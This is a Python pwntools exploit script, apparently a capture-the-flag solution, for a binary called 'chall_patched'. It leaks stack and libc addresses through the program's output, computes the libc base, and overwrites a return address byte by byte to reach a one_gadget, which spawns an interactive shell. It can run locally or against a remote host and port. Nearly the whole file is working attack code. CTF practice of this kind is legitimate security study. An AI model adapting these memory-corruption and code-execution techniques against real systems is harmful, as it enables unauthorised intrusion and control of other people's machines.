from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data, endian),
        32: p32(_data, endian),
        16: p16(_data, endian),
        8:  p8(_data, endian)
    }
    return switcher.get(_arch)

chall = conn()

def check():
    chall.interactive()
    exit()

def _func(_data, _offset, _byte_num):
    _ret = 0
    for i in range(_byte_num):
        _ret += ((_data.count(p(_offset + i, 8))) << (8 * i))
    return _ret

def _write(_offset, _current, _target):
    _ret = b''
    for i in range(3):
        _a = (_target >> (i * 8)) & 0xff
        _b = (_current >> (i * 8)) & 0xff
        _num = _a - _b + (_a < _b) * 0x100
        print(f"{_offset+i} {(_target >> (i * 8)) & 0xff} {((_current >> (i * 8)) & 0xff)} {hex(_num)}")
        _ret += p(_offset + i, 8) * _num
    return _ret

def main():
    payload = b''
    payload = p(-0xf & 0xff, 8)
    payload += p(0x18, 8) * (0xb2 + 0x100 - 0xbc)
    chall.send(payload)
    _leak = chall.recvrepeat(timeout = 5)
    _stack = _func(_leak, 0x10, 8)
    _main = _func(_leak, 0x18, 8)
    libc.address = _func(_leak, 0xb0 + 0x18, 8) - 0x2a28b
    log.info(f"Stack: {hex(_stack)}")
    log.info(f"Main: {hex(_main)}")
    log.info(f"Libc: {hex(libc.address)}")
    _one_gadget = libc.address + 0xef52b
    log.info(f"One gadget: {hex(_one_gadget)}")
    payload = b''
    for i in range(0x10):
        payload += p(-(0x10 + i) & 0xff, 8)
    payload += p(-(0x10 + 0xf) & 0xff, 8)
    payload += p(0x10) * 0x20
    payload += _write(0x18, libc.address + 0x2a1ca, _one_gadget)
    chall.send(payload)
    check()

if __name__ == "__main__":
    main()
